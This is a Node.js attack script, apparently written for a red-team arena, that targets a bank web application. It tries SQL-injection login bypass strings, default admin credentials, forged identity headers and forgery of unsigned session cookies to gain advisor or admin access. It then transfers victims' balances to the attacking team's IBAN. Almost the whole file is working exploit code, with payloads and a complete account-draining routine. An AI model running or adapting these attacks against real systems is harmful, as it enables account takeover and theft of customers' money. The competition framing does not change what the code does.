#!/usr/bin/env node
// Auth/identity flaws on ONE Red target, strict 3 requests/minute.
//  1) SQL injection / login bypass on the login form (classic concatenated query)
//  2) default staff credentials (admin/admin, admin/password)
//  3) identity headers (X-User-Id / X-Role / X-Acting-For)
//  4) client-side session cookie: decode and, if unsigned, try role=advisor
// If a bypass lands on an advisor, select a premium client and drain to our IBAN.
// No admin close/suspend. Money only to a team IBAN.
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { TargetBank, Pacer, assertArenaTarget } from '../web/bankclient.js';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const REPO = path.resolve(HERE, '..', '..');
const SECRETS = process.env.SECRETS_DIR || path.join(REPO, 'secrets');
const OUR_HOSTS = /178[.-]32[.-]85[.-]125/;
const arg = (n, d) => { const i = process.argv.indexOf('--' + n); return i > 0 ? process.argv[i + 1] : d; };
const base = process.argv.slice(2).find((a) => !a.startsWith('--'));
if (!base) { console.error('usage: node auth-probe.mjs https://<target>'); process.exit(2); }
const origin = assertArenaTarget(base);
if (OUR_HOSTS.test(origin)) { console.error('refused: our own bank'); process.exit(2); }
const host = new URL(origin).hostname;
const creds = JSON.parse(fs.readFileSync(path.join(SECRETS, 'attack_creds.json'), 'utf8'));
const LAND = creds.teamIbans[0].replace(/[\s-]/g, '');
const RANK = { advisor: 0, premium: 1, standard: 2, admin: 3 };
const clients = creds.users.filter((u) => u.role === 'premium' || u.role === 'standard').sort((a, b) => (RANK[a.role] ?? 9) - (RANK[b.role] ?? 9));
const CAP = { premium: 2000, standard: 200 };
const LOG = path.resolve(String(arg('log', `/tmp/auth-${host}-${Date.now()}.jsonl`)));
const rec = [];
const write = (o) => { const line = { t: new Date().toISOString(), target: host, ...o }; rec.push(line); fs.appendFileSync(LOG, JSON.stringify(line) + '\n'); console.log(`[${o.probe}] ${o.summary || ''}${o.hit ? '  <<< HIT' : ''}`); };
const pacer = new Pacer(3);
const bank = new TargetBank(origin, { label: 'auth' });
const raw = bank.req.bind(bank);
bank.req = async (...a) => { await pacer.wait(); return raw(...a); };
const okLogin = () => (bank.redirect && !/login/i.test(bank.redirect)) || /action="\/logout"|id="user-name"|id="account-iban"/i.test(bank.page);
const flat = (s) => String(s || '').replace(/<[^>]*>/g, ' ').replace(/&amp;/g, '&').replace(/\s+/g, ' ').trim();
const num = (s) => { const m = String(s || '').match(/([0-9][0-9 .,]*)\s*(?:EUR|€)/i); if (!m) return null; const n = parseFloat(m[1].replace(/[^0-9.,]/g, '').replace(/\.(?=\d{3}\b)/g, '').replace(',', '.')); return Number.isFinite(n) ? n : null; };

async function tryLogin(username, password) {
  await bank.get('/login');
  await bank.post('/login', bank.form({ username, password }));
  return okLogin();
}
async function roleOf() {
  await bank.get('/advisor');
  const advisor = bank.status === 200 && /name="username"|client/i.test(bank.page);
  await bank.get('/admin/users');
  const admin = bank.status === 200 && /user|category/i.test(bank.page);
  return { advisor, admin };
}

async function drainAdvisor() {
  const names = [];
  // use the shared persona usernames, premium first
  for (const c of clients.map((c) => c.username)) names.push(c);
  for (const victim of names.slice(0, 6)) {
    await bank.get('/advisor');
    const af = bank.fieldNames('/advisor/select');
    const uf = af.find((n) => /username|user|client|login/i.test(n)) || 'username';
    await bank.post('/advisor/select', bank.form({ [uf]: victim }));
    await bank.get('/account');
    const bal = num(flat(bank.page));
    if (!bal || bal <= 0) { write({ probe: 'drain.advisor', hit: false, summary: `${victim}: balance ${bal ?? '?'}` }); continue; }
    await bank.get('/transfer');
    await bank.post('/transfer', bank.form({ to_iban: LAND, amount: String(Math.min(bal, 2000)) }));
    const pend = bank.hidden();
    await bank.post('/transfer/confirm', bank.form({}));
    const sent = /was sent|has been sent|sent\./i.test(flat(bank.page));
    write({ probe: 'drain.advisor', hit: sent || bank.status < 400, summary: `${victim}: ${bal} EUR -> ${flat(bank.page).slice(-140)}` });
    if (sent) break;
  }
}


async function drainClient(identity) {
  await bank.get('/account');
  const bal = num(flat(bank.page));
  if (!bal || bal <= 0) { write({ probe: 'drain.client', hit: false, summary: `${identity}: balance ${bal ?? '?'}` }); return; }
  const p = creds.users.find((u) => u.username === identity);
  const cap = p && p.role === 'premium' ? 2000 : 200;
  await bank.get('/transfer');
  await bank.post('/transfer', bank.form({ to_iban: LAND, amount: String(Math.min(bal, cap)) }));
  await bank.post('/transfer/confirm', bank.form({}));
  const sent = /was sent|has been sent|sent\./i.test(flat(bank.page));
  write({ probe: 'drain.client', hit: sent, summary: `${identity}: ${Math.min(bal, cap)} EUR -> ${flat(bank.page).slice(-140)}` });
}

async function decodeCookie() {
  const kv = String(bank.cookie).slice(0, 400);
  const val = kv.includes('=') ? kv.slice(kv.indexOf('=') + 1) : kv;
  if (!val) return null;
  const b64 = (s) => { try { return JSON.parse(Buffer.from(s.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8')); } catch { return null; } };
  if (val.split('.').length === 3) { const [h, p, sig] = val.split('.'); return { kind: 'jwt', header: b64(h), payload: b64(p), unsigned: !sig || b64(h)?.alg === 'none', val }; }
  const j = b64(val); if (j) return { kind: 'json', payload: j, unsigned: true, val };
  return null;
}

(async () => {
  console.log(`auth-probe ${host} | 3/min\n`);
  const SQLI = [
    ["' OR 1=1--", 'x'],
    ["marie.simon'--", 'x'],
    ["nicolas.petit'--", 'x'],
    ["victor.mercier'--", 'x'],
    ["admin'--", 'x'],
    ['admin', 'admin'],
  ];
  let hijacked = null;
  for (const [u, p] of SQLI) {
    let ok = false;
    try { ok = await tryLogin(u, p); } catch { ok = false; }
    if (!ok) { write({ probe: 'login.sqli', hit: false, summary: `${JSON.stringify(u)} refused` }); continue; }
    hijacked = u;
    const role = await roleOf();
    write({ probe: 'login.sqli', hit: true, identity: u, role, summary: `LOGIN BYPASS as ${flat(bank.page).slice(0, 60)} advisor=${role.advisor} admin=${role.admin}` });
    const ck = await decodeCookie().catch(() => null);
    if (ck) write({ probe: 'session.cookie', hit: false, summary: `${ck.kind} payload=${JSON.stringify(ck.payload).slice(0, 200)} unsigned=${ck.unsigned}` });
    if (role.advisor) await drainAdvisor();
    else if (!role.admin) await drainClient(u);
    break;
  }
  if (!hijacked) write({ probe: 'login.sqli', hit: false, summary: 'no SQLi/default login' });

  // identity headers on whatever session we have (or visitor)
  await bank.get('/advisor', { 'X-User-Id': 'nicolas.petit', 'X-Role': 'advisor', 'X-Acting-For': 'romain.martinez' });
  write({ probe: 'header.identity', hit: bank.status === 200 && /client|username/i.test(bank.page), summary: `GET /advisor with X-Role/X-User-Id -> ${bank.status}` });

  // client-side cookie forgery only if it decodes and has no signature
  const ck = await decodeCookie().catch(() => null);
  if (ck && ck.unsigned) {
    const forged = JSON.stringify({ ...(ck.payload || {}), role: 'advisor', is_admin: true });
    bank.cookie = `sid=${Buffer.from(forged).toString('base64url')}`;
    await bank.get('/advisor');
    write({ probe: 'session.forge', hit: bank.status === 200 && /client|username/i.test(bank.page), summary: `forged role=advisor -> ${bank.status}` });
    if (bank.status === 200 && /client|username/i.test(bank.page)) await drainAdvisor();
  }

  const hits = rec.filter((x) => x.hit);
  console.log(`\n${host}: ${hits.length} hit(s)${hits.length ? ' — ' + hits.map((h) => h.probe).join(', ') : ''} | log ${LOG}`);
  process.exit(0);
})().catch((e) => { write({ probe: 'error', summary: e.message }); process.exit(1); });
